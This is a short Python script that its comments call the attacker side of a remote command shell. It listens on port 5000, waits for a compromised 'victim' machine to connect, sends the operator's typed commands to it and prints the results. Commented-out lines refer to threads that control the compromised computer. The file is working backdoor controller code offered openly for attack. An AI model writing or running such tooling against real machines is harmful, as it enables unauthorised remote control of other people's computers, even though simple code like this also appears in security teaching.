import socket

# Server acts as the attacker
with socket.socket() as soc:
    # Listen on all network interfaces and wait for connection
    soc.bind(("0.0.0.0", 5000))
    soc.listen()
    print("Waiting for a connection...")
    client, address = soc.accept()
    print(f"Connection established with {address}")

    command = ""
    # Attacker enters command, send to victim and wait for response
    while command.lower() != "q":
        command = input("Enter Command>>> ")  
        if not command.strip():
            continue

        client.send(command.encode())  
        
        output = client.recv(4096).decode() 
        print(output)
            # threading.Thread(target=send_command, args=(attackerSoc, command)).start()#thread for sending the command to the compromised computer
            # time.sleep(1)
            # threading.Thread(target=print_res, args=(attackerSoc,)).start()#thread for printing the result of the command to the cmd of the attacker